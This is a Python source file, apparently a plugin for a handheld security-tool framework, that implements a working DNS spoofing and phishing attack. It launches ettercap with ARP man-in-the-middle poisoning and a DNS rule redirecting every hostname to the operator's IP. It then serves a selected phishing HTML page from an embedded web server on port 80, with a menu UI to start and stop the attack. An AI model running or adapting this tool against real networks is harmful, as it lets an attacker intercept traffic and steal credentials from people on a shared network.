"""
DNS Spoof — redirect DNS queries to our IP and serve a phishing portal.

Flow: ettercap (ARP MITM + dns_spoof plugin) intercepts DNS queries
      → redirects all A records to our IP
      → embedded Python HTTP server serves selected phishing HTML page.

All subprocess calls use argv[] — no shell=True, no string interpolation.
"""
from __future__ import annotations

import http.server
import threading
import time
from pathlib import Path
from typing import Any, Callable


from flint.core.dependency import Dependency
from flint.core.i18n import N_, tr
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw
from flint.display.config import _default_font
from flint.display.theme import (
    ERROR,
)
from flint.ui.key_hints import render_key_hints
from flint.ui.primitives import HEADER_H
from pixie.screens.detail_screen import DetailScreen, DetailField
from pixie.screens.param_screen import ParamDef, ParamScreen
from pixie.widgets import ROW_H

_ASSETS_DIR = Path(__file__).parent / "assets" / "sites"

_PAD_X = 4
_PAD_Y = 2
_ROW_H = ROW_H  # ADR-0020: tracks pixie.widgets.scrollable_table's row height


def _load_sites() -> list[str]:
    if not _ASSETS_DIR.exists():
        return ["(no sites)"]
    return sorted(p.stem for p in _ASSETS_DIR.glob("*.html"))


_SITES: list[str] = _load_sites()


class _StaticHTTPHandler(http.server.BaseHTTPRequestHandler):
    html_content: str = ""

    def log_message(self, fmt: str, *args: object) -> None:
        pass

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        self._send_html(self.__class__.html_content)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        self.rfile.read(length)
        self._send_html(self.__class__.html_content)


@flint_tool
class DNSSpoofTool(NavigationMixin):
    id = "dns_spoof"
    name = N_("DNS Spoof")
    category = N_("Network")
    icon = chr(0xF630)  # fa-masks-theater
    help_text = N_("""\
Responds to DNS queries with a spoofed IP address.

# Controls
OK      Start / stop
ESC     Exit
""")

    dependencies = [
        Dependency(name="ettercap", required=True),
    ]

    def __init__(self) -> None:
        self._running = False
        self._error: str | None = None
        self._param_screen: ParamScreen | None = None
        self._http_server: http.server.HTTPServer | None = None
        self._ctx: Any = None
        self._iface = "wlan0"
        self._site = _SITES[0] if _SITES else ""
        self._site_idx = 0
        self._lock = threading.Lock()
        self._sites = _SITES

    cli_params: list[ParamDef] = [
        ParamDef(key="iface", label=N_("Iface"), type="string", default="wlan0"),
        ParamDef(key="site", label=N_("Site"), type="enum",
                 default=_SITES[0] if _SITES else "", choices=_SITES),
    ]

    def cli_run(
        self,
        ctx: Any,
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if self._running:
            emit({"type": "line", "text": "dns spoof is already running"})
            return

        self._ctx = ctx
        self._iface = str(args.get("iface", self._iface))
        self._site = str(args.get("site", self._site))
        self._error = None
        self._running = True
        emit({"type": "line", "text": f"dns spoof starting: iface={self._iface} site={self._site}"})
        threading.Thread(target=self._start_attack, daemon=True).start()

        while self._running and not should_stop():
            time.sleep(0.5)

        self._stop_attack()
        if self._error:
            emit({"type": "line", "text": f"error: {self._error}"})
        emit({"type": "result", "data": {"iface": self._iface, "site": self._site, "error": self._error}})

    # ------------------------------------------------------------------
    # Tool contract
    # ------------------------------------------------------------------

    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        self._error = None
        self._running = False
        self._nav_init("CONFIG")

        ifaces = ctx.hal.sys_net_interfaces() or ["eth0"]
        default_iface = self._iface if self._iface in ifaces else ifaces[0]

        self._param_screen = ParamScreen(
            title=tr("DNS Spoof"),
            params=[
                ParamDef(
                    key="iface",
                    label=tr("Iface"),
                    type="iface",
                    default=default_iface,
                    choices=ifaces,
                ),
                ParamDef(
                    key="site",
                    label=tr("Site"),
                    type="enum",
                    default=self._site,
                    choices=self._sites,
                ),
            ],
        )

    def deinit(self, ctx: Any) -> None:
        self._running = False
        self._stop_attack()

    def render(self, c: ScaledDraw, img, theme: Any = None) -> None:
        from flint.ui.theme import Theme  # noqa: PLC0415
        _t = theme or Theme()
        c.rectangle([(0, 0), (img.width, img.height)], fill=_t.bg)

        if self.current_view == "CONFIG":
            self._render_config(c, img, _t)
        else:
            self._render_status(c, img, _t)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self.current_view == "CONFIG":
            return self._on_key_config(ctx, key)
        else:
            return self._on_key_status(ctx, key)

    # ------------------------------------------------------------------
    # Config screen
    # ------------------------------------------------------------------

    def _on_key_config(self, ctx: Any, key: str) -> str | None:
        if self._param_screen is None:
            return None
        result = self._param_screen.on_key(key)
        if result == "RUN":
            v = self._param_screen.values
            self._iface = str(v.get("iface", self._iface))
            self._site = str(v.get("site", self._site))
            self._error = None
            self._running = True
            self._nav_push("STATUS")
            threading.Thread(target=self._start_attack, daemon=True).start()
        elif result == "BACK" or key == "BACK":
            return self._nav_pop()
        return None

    def _render_config(self, c: ScaledDraw, img, _t: Any) -> None:
        if self._error:
            font_xs = _default_font(_t.font_size_xs)
            y = HEADER_H + _PAD_Y + 4
            c.text((_PAD_X, y), tr("ERROR:"), fill=ERROR, font=font_xs)
            y += _ROW_H
            for chunk in [self._error[i : i + 44] for i in range(0, min(len(self._error), 88), 44)]:
                c.text((_PAD_X, y), chunk, fill=ERROR, font=font_xs)
                y += _ROW_H - 2
            render_key_hints(c, img, [("OK", tr("Retry")), ("ESC", tr("Exit"))], text_color=_t.muted)
            return

        if self._param_screen is not None:
            self._param_screen.render(c, img, _t)

    # ------------------------------------------------------------------
    # Status screen
    # ------------------------------------------------------------------

    def _on_key_status(self, ctx: Any, key: str) -> str | None:
        if key in ("OK", "BACK"):
            self._stop_attack()
            self._nav_pop()
        return None

    def _render_status(self, c: ScaledDraw, img, _t: Any) -> None:
        status_text = tr("RUNNING") if self._running else tr("STOPPED")
        fields = [
            DetailField("status", tr("Status"), status_text, accent=self._running),
            DetailField("iface",  tr("Iface"),  self._iface),
            DetailField("site",   tr("Site"),   self._site),
            DetailField("error",  tr("Error"),  self._error or "—"),
        ]
        screen = DetailScreen(title=tr("DNS SPOOF ●"), fields=fields, module_name=self.id)
        screen.render(c, img, _t)

    # ------------------------------------------------------------------
    # Attack lifecycle
    # ------------------------------------------------------------------

    def _start_attack(self) -> None:
        try:
            self._setup_and_run()
        except Exception as exc:
            with self._lock:
                self._error = str(exc)
        finally:
            self._running = False

    def _setup_and_run(self) -> None:
        hal = self._ctx.hal

        # Get our IP on the chosen interface
        rc, out = hal.sys_exec(["ip", "-4", "addr", "show", self._iface])
        our_ip = self._parse_ip(out)
        if not our_ip:
            raise RuntimeError(f"No IPv4 address on {self._iface}")

        # Write ettercap DNS config — redirect * to our IP
        dns_conf = f"* A {our_ip}\n"
        etter_path = "/tmp/flint_etter.dns"
        with open(etter_path, "w") as f:
            f.write(dns_conf)

        # Load site HTML
        site_path = _ASSETS_DIR / f"{self._site}.html"
        if site_path.exists():
            html_content = site_path.read_text(encoding="utf-8", errors="replace")
        else:
            html_content = f"<html><body><h1>{self._site}</h1></body></html>"

        # Start HTTP server in a daemon thread
        threading.Thread(
            target=self._run_http_server,
            args=(html_content,),
            daemon=True,
        ).start()

        # Launch ettercap
        rc, out = hal.sys_exec([
            "ettercap",
            "-T", "-q",
            "-M", "arp:remote",
            "--dns", etter_path,
            "-i", self._iface,
        ])
        if rc != 0 and self._running:
            raise RuntimeError(f"ettercap exited {rc}: {out[:80]}")

    def _parse_ip(self, ip_output: str) -> str | None:
        for token in ip_output.split():
            if "/" in token and not token.startswith("::"):
                candidate = token.split("/")[0]
                parts = candidate.split(".")
                if len(parts) == 4 and all(p.isdigit() for p in parts):
                    return candidate
        return None

    def _run_http_server(self, html_content: str) -> None:
        class _Handler(_StaticHTTPHandler):
            pass

        _Handler.html_content = html_content

        try:
            server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except PermissionError:
            server = http.server.HTTPServer(("0.0.0.0", 8080), _Handler)

        with self._lock:
            self._http_server = server

        server.timeout = 0.5
        while self._running:
            server.handle_request()
        server.server_close()

    def _stop_attack(self) -> None:
        self._running = False

        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None

        if self._ctx is None:
            return

        hal = self._ctx.hal
        hal.sys_exec(["pkill", "-f", "ettercap"])
